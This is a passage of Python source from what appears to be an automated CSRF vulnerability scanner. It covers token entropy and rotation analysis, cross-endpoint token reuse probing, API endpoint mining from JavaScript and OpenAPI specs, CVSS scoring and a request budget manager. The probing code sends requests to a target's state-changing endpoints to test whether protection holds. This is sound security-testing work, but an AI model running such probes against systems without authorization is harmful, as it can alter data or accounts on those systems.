        "spring":  " Spring: configure CsrfConfigurer and do not disable csrf().",
        "laravel": " Laravel: do not remove VerifyCsrfToken middleware from protected routes.",
        "express": " Express: use csurf or csrf-csrf middleware on all state-changing routes.",
    }
    return base + fw_notes.get(framework.lower(), "")


def _cvss(finding_type: FindingType, severity: Severity) -> Tuple[str, float]:
    _MAP = {
        FindingType.MISSING_CSRF_TOKEN:    ("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N", 6.5),
        FindingType.WEAK_TOKEN_VALIDATION: ("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N", 6.5),
        FindingType.LOGIN_CSRF:            ("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N", 8.1),
        FindingType.JSON_CSRF_VECTOR:      ("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N", 6.5),
        FindingType.MULTISTEP_CSRF_GAP:    ("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N", 6.5),
        FindingType.WEAK_ORIGIN_CHECK:     ("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N", 6.5),
        FindingType.NULL_ORIGIN_ACCEPTED:  ("CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:N/I:H/A:N", 5.9),
        FindingType.CONTENT_TYPE_BYPASS:   ("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N", 6.5),
        FindingType.COOKIE_SESSION_ONLY:     ("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N", 6.5),
        FindingType.TOKEN_NOT_VALIDATED:     ("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N", 6.5),
        FindingType.SENSITIVE_ACTION_NO_REAUTH: ("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N", 8.1),
        FindingType.FRAMEWORK_CSRF_BROKEN:   ("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N", 6.5),
    }
    return _MAP.get(finding_type, ("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:L/A:N", 4.3))


# ═══════════════════════════════════════════════════════════════════════════════
# §7  ADAPTIVE BUDGET MANAGER
# ═══════════════════════════════════════════════════════════════════════════════


# ═══════════════════════════════════════════════════════════════════════════════
# §v2-A  NEW ENUMERATIONS (v2.0)
# ═══════════════════════════════════════════════════════════════════════════════

class TokenRotationPolicy(str, Enum):
    """v2.0: Token lifecycle detection."""
    PER_REQUEST  = "per_request"    # New token every response — strongest
    PER_SESSION  = "per_session"    # One token per auth session
    ON_LOGIN     = "on_login"       # Rotates only at login
    STATIC       = "static"         # Never changes — critical weakness
    UNKNOWN      = "unknown"


class TokenScope(str, Enum):
    """v2.0: Cross-endpoint token reuse analysis."""
    PER_ACTION   = "per_action"     # Tied to specific action — best
    PER_ENDPOINT = "per_endpoint"   # Different token per route
    PER_SESSION  = "per_session"    # One token, all endpoints
    GLOBAL       = "global"         # Same token everywhere — worst
    UNKNOWN      = "unknown"


# ═══════════════════════════════════════════════════════════════════════════════
# §v3-A  SEMANTIC STATE HASHER (v3.0)
# Hashes ONLY semantically meaningful fields; ignores volatile system fields.
# Fixes the core FP problem: "endpoint response changes" ≠ "state was modified"
# ═══════════════════════════════════════════════════════════════════════════════

class SemanticStateHasher:
    """
    v3.0: Properly separates meaningful state from natural variance.

    FALSE POSITIVE ROOT CAUSE: v2.0 flagged endpoints as vulnerable when
    timestamps, request IDs, or cache fields changed between two responses.
    That's not state modification—that's clock ticking.

    This hasher strips ALL volatile system fields before hashing, leaving
    only business-logic state: balances, names, roles, settings, statuses.
    """

    # Fields that change naturally on every response—never meaningful for CSRF
    _VOLATILE_JSON_KEYS: Set[str] = {
        "timestamp", "ts", "time", "datetime", "created_at", "updated_at",
        "expires_at", "last_seen", "last_modified", "modified_at", "refreshed_at",
        "request_id", "requestid", "req_id", "reqid", "trace_id", "traceid",
        "correlation_id", "x_request_id", "nonce", "jti", "iat", "exp",
        "session_id", "sessionid", "_session", "sid", "etag", "version",
        "cache_key", "cache_control", "_id", "_ts", "_version", "_etag",
        "generated", "generated_at", "response_time", "elapsed", "duration",
        "server_time", "age", "uuid", "guid", "random", "rand", "seed",
    }

    # HTML patterns that indicate volatile content (not business state)
    _VOLATILE_HTML_RE = [
        re.compile(r'\d{4}-\d{2}-\d{2}[T ]\d{2}:\d{2}:\d{2}(\.\d+)?(Z|[+-]\d{2}:?\d{2})?'),
        re.compile(r'nonce=["\']?[a-zA-Z0-9+/=_\-]{8,}["\']?', re.I),
        re.compile(r'_=[0-9]{10,13}'),                     # jQuery cache-buster
        re.compile(r'v=[0-9a-f]{8,}'),                     # asset versioning
        re.compile(r'"(request_id|trace_id|nonce|jti)"\s*:\s*"[^"]{4,}"', re.I),
        re.compile(r'csrf[_\-]?token["\']?\s*[:=]\s*["\']?[a-zA-Z0-9+/=_\-]{8,}', re.I),
        re.compile(r'<meta[^>]+csrf[^>]+>', re.I),
    ]

    # Success indicators: these ARE meaningful—state changed
    _SUCCESS_KEYWORDS = frozenset([
        "success", "created", "updated", "saved", "accepted", "processed",
        "completed", "confirmed", "approved", "transferred", "deleted",
        "added", "removed", "changed", "modified", "submitted", "executed",
    ])

    # Error/rejection indicators: these mean validation occurred
    _REJECTION_KEYWORDS = frozenset([
        "error", "invalid", "rejected", "denied", "unauthorized", "forbidden",
        "bad request", "not found", "conflict", "failed", "expired", "mismatch",
        "token", "csrf", "forgery", "forged",
    ])

    # Cache hit indicators in response headers
    _CACHE_HIT_HEADERS = {"x-cache", "cf-cache-status", "x-drupal-cache",
                          "x-varnish", "x-proxy-cache", "x-nginx-cache"}

    @classmethod
    def hash_json(cls, obj: Any, depth: int = 0) -> str:
        """Hash only semantically meaningful fields from a JSON object."""
        if depth > 8:
            return hashlib.sha256(str(obj).encode()).hexdigest()[:16]

        if isinstance(obj, dict):
            meaningful = {}
            for k, v in obj.items():
                if k.lower().replace("-", "_") not in cls._VOLATILE_JSON_KEYS:
                    meaningful[k] = cls._stable_value(v, depth + 1)
            return hashlib.sha256(
                json.dumps(meaningful, sort_keys=True, default=str).encode()
            ).hexdigest()

        if isinstance(obj, list):
            parts = [cls._stable_value(item, depth + 1) for item in obj[:50]]
            return hashlib.sha256(json.dumps(parts, default=str).encode()).hexdigest()

        return hashlib.sha256(str(obj).encode()).hexdigest()

    @classmethod
    def _stable_value(cls, v: Any, depth: int) -> Any:
        if isinstance(v, dict):
            return {k: cls._stable_value(vv, depth + 1)
                    for k, vv in v.items()
                    if k.lower().replace("-","_") not in cls._VOLATILE_JSON_KEYS}
        if isinstance(v, list):
            return [cls._stable_value(item, depth + 1) for item in v[:20]]
        return v

    @classmethod
    def hash_html(cls, html: str) -> str:
        """Hash HTML after stripping all volatile markers."""
        cleaned = html
        for pat in cls._VOLATILE_HTML_RE:
            cleaned = pat.sub("__V__", cleaned)
        return hashlib.sha256(cleaned.encode("utf-8", errors="replace")).hexdigest()

    @classmethod
    def hash_response(cls, response: requests.Response) -> str:
        """Smart hash: detects content type, applies appropriate hasher."""
        ct = response.headers.get("Content-Type", "")
        body = response.text or ""
        if "json" in ct:
            try:
                return cls.hash_json(response.json())
            except Exception:
                pass
        return cls.hash_html(body)

    @classmethod
    def is_response_cached(cls, response: requests.Response) -> bool:
        """Returns True if the response came from a cache—NOT from live computation."""
        hdrs_lower = {k.lower(): v.lower() for k, v in response.headers.items()}
        for ch in cls._CACHE_HIT_HEADERS:
            val = hdrs_lower.get(ch, "")
            if any(x in val for x in ("hit", "cached", "true", "1", "fresh")):
                return True
        # Age header > 10s strongly suggests caching
        try:
            age = int(hdrs_lower.get("age", "0"))
            if age > 10:
                return True
        except (ValueError, TypeError):
            pass
        return False

    @classmethod
    def response_semantic_meaning(cls, response: requests.Response,
                                  baseline_body: str = "") -> Dict[str, Any]:
        """
        Extracts semantic meaning from response—what did the server actually do?
        Returns a dict with keys: success, rejected, cached, state_change_evidence.
        """
        body = (response.text or "").lower()
        cached = cls.is_response_cached(response)
        has_success = any(kw in body for kw in cls._SUCCESS_KEYWORDS)
        has_rejection = any(kw in body for kw in cls._REJECTION_KEYWORDS)

        # Look for state change evidence: transaction IDs, confirmation numbers
        state_evidence = {}
        for pattern, name in [
            (r'(?:transaction|tx)[_\-]?id["\s:=]+([a-zA-Z0-9\-]{4,})', "transaction_id"),
            (r'confirmation[_\-]?(?:number|code)["\s:=]+([a-zA-Z0-9\-]{4,})', "confirmation"),
            (r'balance["\s:=]+[\$€£]?([\d,\.]+)', "balance"),
            (r'order[_\-]?id["\s:=]+([a-zA-Z0-9\-]{4,})', "order_id"),
            (r'receipt[_\-]?(?:id|number)["\s:=]+([a-zA-Z0-9\-]{4,})', "receipt"),
        ]:
            m = re.search(pattern, response.text or "", re.I)
            if m:
                state_evidence[name] = m.group(1)

        # Baseline comparison for regression detection
        body_changed = False
        if baseline_body:
            bl_hash = cls.hash_html(baseline_body)
            resp_hash = cls.hash_html(response.text or "")
            body_changed = (bl_hash != resp_hash)

        return {
            "success": has_success and not has_rejection,
            "rejected": has_rejection,
            "cached": cached,
            "state_change_evidence": state_evidence,
            "body_meaningfully_changed": body_changed,
            "status_code": response.status_code,
        }


# Legacy compatibility alias
class SemanticHasher:
    _VOLATILE_PATTERNS = [
        re.compile(r'\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}'),
        re.compile(r'\d{1,2}:\d{2}(:\d{2})?\s*(am|pm)?', re.I),
        re.compile(r'nonce=["\']?[a-zA-Z0-9+/=]{8,}'),
        re.compile(r'_=[0-9]{10,}'),
        re.compile(r'[a-f0-9]{32,}'),
        re.compile(r'Last.?updated?:.*?(\n|<)', re.I | re.S),
    ]

    @classmethod
    def normalize(cls, html: str) -> str:
        for pat in cls._VOLATILE_PATTERNS:
            html = pat.sub("__VOLATILE__", html)
        return html

    @classmethod
    def hash(cls, html: str) -> str:
        return hashlib.sha256(cls.normalize(html).encode()).hexdigest()[:20]

    @classmethod
    def structural_sim_delta(cls, a: str, b: str) -> float:
        na, nb = cls.normalize(a), cls.normalize(b)
        def _grams(s: str) -> Set[str]:
            return {s[i:i+4] for i in range(len(s)-3)}
        ga, gb = _grams(na), _grams(nb)
        if not ga and not gb: return 0.0
        union = ga | gb; inter = ga & gb
        return 1.0 - (len(inter) / len(union)) if union else 0.0


# ═══════════════════════════════════════════════════════════════════════════════
# §v2-C  TOKEN ENTROPY ANALYZER (v2.0)
# Shannon entropy + pattern prediction scoring
# ═══════════════════════════════════════════════════════════════════════════════

class TokenEntropyAnalyzer:
    """
    Analyzes CSRF token quality using Shannon entropy and pattern detection.
    Low entropy → predictable token → easier to forge.
    """

    @staticmethod
    def shannon_entropy(token: str) -> float:
        """Calculate Shannon entropy in bits per character."""
        if not token: return 0.0
        freq: Dict[str, int] = {}
        for ch in token:
            freq[ch] = freq.get(ch, 0) + 1
        total = len(token)
        return -sum((c/total) * (c/total).bit_length() if c > 0 else 0
                    for c in freq.values())

    @classmethod
    def _shannon_correct(cls, token: str) -> float:
        """Correct Shannon entropy using log2."""
        import math
        if not token: return 0.0
        freq: Dict[str, int] = {}
        for ch in token: freq[ch] = freq.get(ch, 0) + 1
        total = len(token)
        return -sum((c/total) * math.log2(c/total) for c in freq.values() if c > 0)

    @classmethod
    def analyze(cls, token: str) -> Dict[str, Any]:
        """Full token quality analysis."""
        if not token:
            return {"entropy": 0.0, "quality": "EMPTY", "score": 0, "issues": ["token_empty"]}

        entropy  = cls._shannon_correct(token)
        length   = len(token)
        issues   = []
        score    = 10  # Start perfect, deduct

        # Entropy check
        if entropy < 2.0:
            issues.append("very_low_entropy"); score -= 4
        elif entropy < 3.5:
            issues.append("low_entropy"); score -= 2

        # Length check
        if length < 16:
            issues.append("token_too_short"); score -= 3
        elif length < 24:
            issues.append("token_slightly_short"); score -= 1

        # Pattern checks
        if re.match(r'^\d+$', token):
            issues.append("numeric_only"); score -= 3
        if re.match(r'^[a-f0-9]+$', token, re.I) and length < 32:
            issues.append("short_hex_predictable"); score -= 1
        # Sequential pattern
        chars = [ord(c) for c in token]
        diffs = [chars[i+1]-chars[i] for i in range(len(chars)-1)]
        if len(set(diffs)) <= 2:
            issues.append("sequential_pattern"); score -= 4

        quality = (
            "CRITICAL" if score <= 2 else
            "WEAK"     if score <= 5 else
            "MODERATE" if score <= 7 else
            "STRONG"
        )
        return {
            "entropy":   round(entropy, 3),
            "length":    length,
            "quality":   quality,
            "score":     max(0, score),
            "issues":    issues,
        }


# ═══════════════════════════════════════════════════════════════════════════════
# §v2-D  TOKEN ROTATION ANALYZER (v2.0)
# Detects per-request / per-session / static / on-login rotation policies
# ═══════════════════════════════════════════════════════════════════════════════

class TokenRotationAnalyzer:
    """
    Detects CSRF token rotation policy by collecting multiple samples.
    Policy detection feeds directly into technique selection priority.
    """

    def __init__(self, client: "HTTPClient", cfg: "ScanConfig"):
        self._client = client
        self._cfg    = cfg

    def detect_policy(
        self, ep: "Endpoint", n_samples: int = 5
    ) -> Tuple[TokenRotationPolicy, Dict[str, Any]]:
        """
        Collect n_samples tokens from the endpoint and classify rotation policy.
        """
        tokens: List[str] = []
        for _ in range(n_samples):
            try:
                resp = self._client.get(ep.url, pool="tier0")
                if resp:
                    ti = _extract_tokens(resp)
                    if ti.present and ti.value:
                        tokens.append(ti.value)
                time.sleep(0.08)
            except Exception:
                pass

        if not tokens:
            return TokenRotationPolicy.UNKNOWN, {"tokens_found": 0}

        unique = list(dict.fromkeys(tokens))  # preserve order, dedup
        n      = len(tokens)
        u      = len(unique)

        if u == n:
            policy = TokenRotationPolicy.PER_REQUEST
        elif u == 1:
            policy = TokenRotationPolicy.STATIC
        elif u <= max(2, n // 4):
            policy = TokenRotationPolicy.ON_LOGIN
        else:
            policy = TokenRotationPolicy.PER_SESSION

        entropy_scores = [TokenEntropyAnalyzer.analyze(t) for t in unique[:3]]
        avg_entropy    = sum(e["entropy"] for e in entropy_scores) / len(entropy_scores) if entropy_scores else 0

        return policy, {
            "tokens_found":   n,
            "unique_tokens":  u,
            "avg_entropy":    round(avg_entropy, 3),
            "entropy_detail": entropy_scores[:1],
            "sample_lengths": [len(t) for t in unique[:3]],
        }


# ═══════════════════════════════════════════════════════════════════════════════
# §v2-E  TOKEN SCOPE ANALYZER (v2.0)
# Tests whether a token from endpoint A works on endpoint B/C/D
# ═══════════════════════════════════════════════════════════════════════════════

class TokenScopeAnalyzer:
    """
    Determines whether CSRF tokens are globally reusable or scoped to a
    specific endpoint/action/session.
    """

    def __init__(self, client: "HTTPClient", cfg: "ScanConfig"):
        self._client = client
        self._cfg    = cfg

    def analyze_scope(
        self, source_ep: "Endpoint", target_eps: List["Endpoint"],
        source_token: str,
    ) -> Tuple[TokenScope, Dict]:
        """
        Try source_token against target_eps.
        Returns scope classification + details.
        """
        if not source_token or not target_eps:
            return TokenScope.UNKNOWN, {}

        accepted_on: List[str] = []
        rejected_on: List[str] = []

        for ep in target_eps[:5]:  # Cap at 5 to avoid budget drain
            if ep.url == source_ep.url: continue
            try:
                data  = dict(ep.default_data or {p: "test_scope" for p in ep.params[:3]})
                # Inject token from source endpoint
                for field in ("csrf_token","csrfmiddlewaretoken","_token","authenticity_token"):
                    data[field] = source_token
                resp = self._client.request(ep.method, ep.url, data=data, pool="tier0")
                if resp and resp.status_code not in (403, 401, 400):
                    accepted_on.append(ep.url)
                else:
                    rejected_on.append(ep.url)
            except Exception:
                pass

        total  = len(accepted_on) + len(rejected_on)
        if total == 0:
            return TokenScope.UNKNOWN, {}

        accept_rate = len(accepted_on) / total

        if accept_rate >= 0.8:
            scope = TokenScope.GLOBAL
        elif accept_rate >= 0.4:
            scope = TokenScope.PER_SESSION
        elif accept_rate >= 0.1:
            scope = TokenScope.PER_ENDPOINT
        else:
            scope = TokenScope.PER_ACTION

        return scope, {
            "accepted_on":   accepted_on[:3],
            "rejected_on":   rejected_on[:3],
            "accept_rate":   round(accept_rate, 3),
            "endpoints_tested": total,
        }



# ═══════════════════════════════════════════════════════════════════════════════
# §v2-F  JAVASCRIPT API MINER (v2.0)
# Extracts API routes from JS bundles using 5 regex patterns
# ═══════════════════════════════════════════════════════════════════════════════

@dataclass
class MinedEndpoint:
    """Endpoint discovered via JavaScript analysis."""
    endpoint:     str
    method:       str
    required_params: List[str]  = field(default_factory=list)
    optional_params: List[str]  = field(default_factory=list)
    auth_required:   bool       = False
    source:          str        = "js_mine"
    confidence:      float      = 0.7
    payload_hints:   Dict       = field(default_factory=dict)
    source_context:  str        = ""


class JavaScriptAPIMiner:
    """
    Mines JavaScript bundles for API endpoints using 5 pattern families.
    Pattern 1: fetch()   Pattern 2: axios    Pattern 3: $.ajax
    Pattern 4: Angular   Pattern 5: React useEffect
    """

    # Pattern 1: Fetch API
    _P1_FETCH = re.compile(
        r"""fetch\s*\(\s*['"`]([^'"`\s]{3,200})['"`]\s*,\s*\{[^}]{0,400}?method\s*:\s*['"`](GET|POST|PUT|DELETE|PATCH)['"`]""",
        re.S | re.I
    )
    # Pattern 1b: fetch with no options (GET implied)
    _P1B_FETCH = re.compile(
        r"""fetch\s*\(\s*['"`]([/][^'"`\s]{2,150})['"`]\s*\)""", re.I
    )
    # Pattern 2: Axios
    _P2_AXIOS = re.compile(
        r"""axios\s*\.\s*(get|post|put|delete|patch)\s*\(\s*['"`]([^'"`\s]{3,200})['"`]""",
        re.I
    )
    # Pattern 3: jQuery AJAX
    _P3_JQ = re.compile(
        r"""\$\s*\.\s*ajax\s*\(\s*\{[^}]{0,500}?url\s*:\s*['"`]([^'"`\s]{3,200})['"`][^}]{0,300}?type\s*:\s*['"`](GET|POST|PUT|DELETE)['"`]""",
        re.S | re.I
    )
    # Pattern 3b: $.post / $.get shortcuts
    _P3B_JQ  = re.compile(
        r"""\$\s*\.\s*(post|get)\s*\(\s*['"`]([^'"`\s]{3,200})['"`]""", re.I
    )
    # Pattern 4: Angular HttpClient
    _P4_NG = re.compile(
        r"""this\s*\.\s*http\s*\.\s*(get|post|put|delete|patch)\s*(?:<[^>]+>)?\s*\(\s*['"`]([^'"`\s]{3,200})['"`]""",
        re.I
    )
    # Pattern 5: React useEffect + fetch
    _P5_REACT = re.compile(
        r"""useEffect\s*\(\s*\(\s*\)\s*=>\s*\{[^}]{0,500}?fetch\s*\(\s*['"`]([^'"`\s]{3,200})['"`]""",
        re.S | re.I
    )

    # Payload parameter extraction
    _BODY_PARAMS = re.compile(
        r"""(?:body|data|payload)\s*:\s*(?:JSON\.stringify\s*\()?\s*\{([^}]{0,400})\}""",
        re.S | re.I
    )
    _PARAM_KEY = re.compile(r"""['"]?(\w+)['"]?\s*:""")

    # Auth header detection
    _AUTH_HDR = re.compile(
        r"""[Aa]uthorization|[Xx]-[Aa][Pp][Ii]-[Kk]ey|[Bb]earer""", re.I
    )

    @classmethod
    def mine(cls, js_content: str, base_url: str = "") -> List[MinedEndpoint]:
        """Extract all API endpoints from JavaScript source."""
        results: Dict[str, MinedEndpoint] = {}

        def _add(ep: str, method: str, ctx: str = "", confidence: float = 0.7) -> None:
            method = method.upper()
            if not ep.startswith(("/", "http")):
                return
            if len(ep) > 300 or "\n" in ep:
                return
            key = f"{method}:{ep}"
            if key not in results:
                params = cls._extract_params(ctx)
                auth   = bool(cls._AUTH_HDR.search(ctx)) if ctx else False
                results[key] = MinedEndpoint(
                    endpoint       = ep,
                    method         = method,
                    required_params= params,
                    auth_required  = auth,
                    confidence     = confidence,
                    source_context = ctx[:120],
                )

        # P1: fetch
        for m in cls._P1_FETCH.finditer(js_content):
            _add(m.group(1), m.group(2), js_content[max(0,m.start()-200):m.end()+200], 0.88)

        # P1b: fetch GET implied
        for m in cls._P1B_FETCH.finditer(js_content):
            _add(m.group(1), "GET", "", 0.6)

        # P2: axios
        for m in cls._P2_AXIOS.finditer(js_content):
            method, ep = m.group(1), m.group(2)
            _add(ep, method, js_content[max(0,m.start()-200):m.end()+200], 0.90)

        # P3: $.ajax
        for m in cls._P3_JQ.finditer(js_content):
            _add(m.group(1), m.group(2), js_content[max(0,m.start()-200):m.end()+200], 0.82)

        # P3b: $.post/$.get
        for m in cls._P3B_JQ.finditer(js_content):
            _add(m.group(2), m.group(1), "", 0.75)

        # P4: Angular HttpClient
        for m in cls._P4_NG.finditer(js_content):
            _add(m.group(2), m.group(1),
                 js_content[max(0,m.start()-200):m.end()+200], 0.85)

        # P5: React useEffect
        for m in cls._P5_REACT.finditer(js_content):
            _add(m.group(1), "GET", "", 0.65)

        return list(results.values())

    @classmethod
    def _extract_params(cls, ctx: str) -> List[str]:
        """Extract parameter names from body/data literal in JS context."""
        m = cls._BODY_PARAMS.search(ctx)
        if not m: return []
        body_str = m.group(1)
        return [k.strip() for k in cls._PARAM_KEY.findall(body_str)][:8]


# ═══════════════════════════════════════════════════════════════════════════════
# §v2-G  OPENAPI / SWAGGER SPEC PARSER (v2.0)
# Parses OpenAPI v2/v3 specs to discover state-changing endpoints
# ═══════════════════════════════════════════════════════════════════════════════

class OpenAPISpecParser:
    """
    Parses OpenAPI v2 (Swagger) and v3 specifications.
    Discovers all state-changing endpoints, security schemes, and response schemas.
    Common discovery paths: /openapi.json, /swagger.json, /api/docs, /api-docs
    """
    _COMMON_PATHS = [
        "/openapi.json", "/api/openapi.json", "/openapi.yaml",
        "/swagger.json", "/swagger/v1/swagger.json",
        "/api-docs", "/api/docs", "/api/swagger.json",
        "/v1/api-docs", "/v2/api-docs", "/v3/api-docs",
    ]
    _STATE_METHODS  = {"post", "put", "patch", "delete"}
    _SUCCESS_CODES  = {"200", "201", "204", "302"}

    def __init__(self, client: "HTTPClient", cfg: "ScanConfig"):
        self._client = client
        self._cfg    = cfg

    def discover_and_load(self) -> List["Endpoint"]:
        """Try common spec paths + configured openapi_url."""
        spec_url = self._cfg.openapi_url
        eps: List[Endpoint] = []

        urls_to_try = []
        if spec_url:
            urls_to_try.append(spec_url)
        base = self._cfg.target.rstrip("/")
        urls_to_try.extend(base + p for p in self._COMMON_PATHS)

        for url in urls_to_try:
            spec = self._fetch_spec(url)
            if spec:
                parsed = self._parse(spec)
                if parsed:
                    info(f"  [OpenAPI] Loaded {len(parsed)} endpoint(s) from {url}")
                    eps = parsed
                    break
        return eps

    def _fetch_spec(self, url: str) -> Optional[Dict]:
        try:
            resp = self._client.get(url, pool="tier0")
            if not resp or resp.status_code != 200: return None
            ct = resp.headers.get("Content-Type", "")
            if "json" in ct or url.endswith(".json"):
                return resp.json()
            if "yaml" in ct or url.endswith((".yaml", ".yml")):
                try:
                    import yaml
                    return yaml.safe_load(resp.text)
                except ImportError:
                    warn("[OpenAPI] Missing optional dependency 'pyyaml'. YAML OpenAPI spec parsing might fail or fall back.")
                    warn("[OpenAPI] Action: Run 'pip install pyyaml' to enable full YAML spec parsing support.")
                    return self._yaml_fallback(resp.text)
        except Exception:
            return None

    @staticmethod
    def _yaml_fallback(text: str) -> Optional[Dict]:
        """If PyYAML unavailable, only parse JSON-compatible spec."""
        try:
            return json.loads(text)  # Some "yaml" specs are valid JSON
        except Exception:
            return None

    def _parse(self, spec: Dict) -> List[Endpoint]:
        eps: List[Endpoint] = []
        # Detect OpenAPI version
        version = spec.get("openapi", spec.get("swagger", ""))
        paths   = spec.get("paths", {})
        base    = self._cfg.target.rstrip("/")
        servers = spec.get("servers", [{}])
        if servers and isinstance(servers, list) and servers[0].get("url"):
            srv = servers[0]["url"]
            if srv.startswith("http"):
                base = srv.rstrip("/")

        for path, path_item in paths.items():
            if not isinstance(path_item, dict): continue
            for method, op in path_item.items():
                if method.lower() not in ("get","post","put","patch","delete","head"): continue
                if not isinstance(op, dict): continue
                if op.get("deprecated"): continue

                url = base + path

                # Extract parameters
                params: List[str] = []
                for param in op.get("parameters", []):
                    if isinstance(param, dict):
                        name = param.get("name")
                        if name: params.append(str(name))

                # Extract body params (OpenAPI v3)
                req_body = op.get("requestBody", {})
                if isinstance(req_body, dict):
                    content = req_body.get("content", {})
                    for ct_val in content.values():
                        schema = ct_val.get("schema", {})
                        props  = schema.get("properties", {})
                        params.extend(str(k) for k in props.keys())

                # Auth detection
                auth_required = bool(op.get("security", spec.get("security", [])))

                # State-changing?
                is_state = method.lower() in self._STATE_METHODS
                # GET with state-changing response schema
                responses = op.get("responses", {})
                if not is_state:
                    for code, resp_schema in responses.items():
                        if str(code) in ("201", "204"):
                            is_state = True; break

                if not is_state and method.lower() == "get":
                    continue  # Skip pure read-only GETs

                risk = 70 if method.lower() in ("delete", "put") else 50
                ep = Endpoint(
                    url       = url,
                    method    = method.upper(),
                    params    = list(dict.fromkeys(params))[:12],
                    source    = "openapi",
                    is_auth_ep= auth_required,
                    csrf_risk = risk,
                )
                eps.append(ep)
        return eps


class AdaptiveBudgetManager:
    """
    Three-mode budget allocation — mirrors LDAPi's AdaptiveBudgetManager.
    Mode A (Minimal):    < 5 endpoints, obvious protection — 80 requests
    Mode B (Standard):   Default — 300 requests
    Mode C (High-Value): Auth endpoints / no protection found — 800 requests

    Pool ratios [tier0, token_test, replay_verify, workflow, emergency]:
    """
    _RATIOS = {
        BudgetMode.MINIMAL.value:    [0.20, 0.20, 0.40, 0.15, 0.05],
        BudgetMode.STANDARD.value:   [0.15, 0.20, 0.45, 0.15, 0.05],
        BudgetMode.HIGH_VALUE.value: [0.10, 0.15, 0.50, 0.18, 0.07],
    }
    _TOTALS = {
        BudgetMode.MINIMAL.value:    80,
        BudgetMode.STANDARD.value:   300,
        BudgetMode.HIGH_VALUE.value: 800,
    }
    POOL_TIER0    = "tier0"
    POOL_TOKEN    = "token_test"
    POOL_REPLAY   = "replay_verify"
    POOL_WORKFLOW = "workflow"
    POOL_EMERGENCY= "emergency"

    def __init__(self, cfg: ScanConfig):
        self._cfg  = cfg
        self._lock = threading.Lock()
        self._mode = BudgetMode.STANDARD
        self._pools: Dict[str, int] = {}
        self._used:  Dict[str, int] = {}
        self._total  = cfg.request_budget
        self._signal_active = False
        self._initialized   = False
        self._pre_burned    = 0

    def select_mode(self, ep_count: int, auth_eps: bool, no_protection: bool) -> BudgetMode:
        if no_protection or auth_eps:
            self._mode = BudgetMode.HIGH_VALUE
        elif ep_count < 5:
            self._mode = BudgetMode.MINIMAL
        else:
            self._mode = BudgetMode.STANDARD
        return self._mode

    def initialize(self, ep_count: int) -> None:
        mk = self._mode.value
        base = self._TOTALS[mk]
        if self._mode == BudgetMode.HIGH_VALUE:
            self._total = max(base, ep_count * 40)
        else:
            self._total = min(base, self._cfg.request_budget)
        ratios = self._RATIOS[mk]
        pool_names = [self.POOL_TIER0, self.POOL_TOKEN, self.POOL_REPLAY,
                      self.POOL_WORKFLOW, self.POOL_EMERGENCY]
        with self._lock:
            # Fix: pre-burned requests are overhead (liveness/framework probes).
            # Subtract them from total BEFORE computing per-pool sizes so that
            # each pool gets its correct fraction of the *remaining* budget.
            # Clamp to at least 10 so no pool ever rounds to 0.
            effective = max(10, self._total - self._pre_burned)
            for name, ratio in zip(pool_names, ratios):
                alloc = max(3, int(effective * ratio))
                self._pools[name] = alloc
                self._used[name]  = 0
            # v3.0: ensure tier0 (baseline) has at least 4 requests per endpoint
            # prevents baseline starvation on large endpoint lists
            min_tier0 = max(ep_count * 4, 40)
            if self._pools[self.POOL_TIER0] < min_tier0:
                deficit = min_tier0 - self._pools[self.POOL_TIER0]
                # Take from replay (largest pool) to cover baseline deficit
                replay_give = min(deficit, self._pools.get(self.POOL_REPLAY, 0) // 3)
                self._pools[self.POOL_TIER0]  += replay_give
                self._pools[self.POOL_REPLAY] -= replay_give
            self._initialized = True
            info(f"  Budget initialized: {effective} effective requests "
                 f"({self._pre_burned} pre-burned) "
                 f"tier0={self._pools[self.POOL_TIER0]} "
                 f"token={self._pools[self.POOL_TOKEN]} "
                 f"replay={self._pools[self.POOL_REPLAY]}")

    def _acquire(self, pool: str, count: int = 1) -> bool:
        with self._lock:
            if not self._initialized:
                pre = sum(self._used.values())
                if pre + count <= self._cfg.request_budget:
                    self._used[pool] = self._used.get(pool, 0) + count
                    self._pre_burned += count
                    return True
                return False
            if self._used.get(pool, 0) + count <= self._pools.get(pool, 0):
                self._used[pool] += count
                return True
            return False

    def acquire_tier0(self)    -> bool: return self._acquire(self.POOL_TIER0)
    def acquire_token(self)    -> bool: return self._acquire(self.POOL_TOKEN)
    def acquire_replay(self)   -> bool: return self._acquire(self.POOL_REPLAY)
    def acquire_workflow(self) -> bool: return self._acquire(self.POOL_WORKFLOW)
    def acquire_emergency(self)-> bool:
        return self._acquire(self.POOL_EMERGENCY) if self._signal_active else False

    def signal_active(self, v: bool) -> None:
        with self._lock: self._signal_active = v

    def total_used(self) -> int:
        with self._lock: return sum(self._used.values())

    def donate_unused(self, from_pool: str) -> None:
        if not self._initialized: return
        with self._lock:
            unused = self._pools.get(from_pool, 0) - self._used.get(from_pool, 0)
            if unused > 0 and from_pool != self.POOL_REPLAY:
                self._pools[self.POOL_REPLAY] = self._pools.get(self.POOL_REPLAY, 0) + unused
                self._pools[from_pool] = self._used.get(from_pool, 0)

    @property
    def mode(self) -> BudgetMode: return self._mode
    @property
    def total(self) -> int: return self._total


# ═══════════════════════════════════════════════════════════════════════════════
# §8  ADAPTIVE RATE CONTROLLER
# ═══════════════════════════════════════════════════════════════════════════════

class AdaptiveRateController:
    """
    Handles 429 responses with exponential backoff + jitter.
    Mirrors LDAPi's AdaptiveRateController.
    Critical for CSRF testing — sensitive endpoints (password-change,
    transfer) are frequently rate-limited.
    """
    def __init__(self, base_rps: float = 3.0):
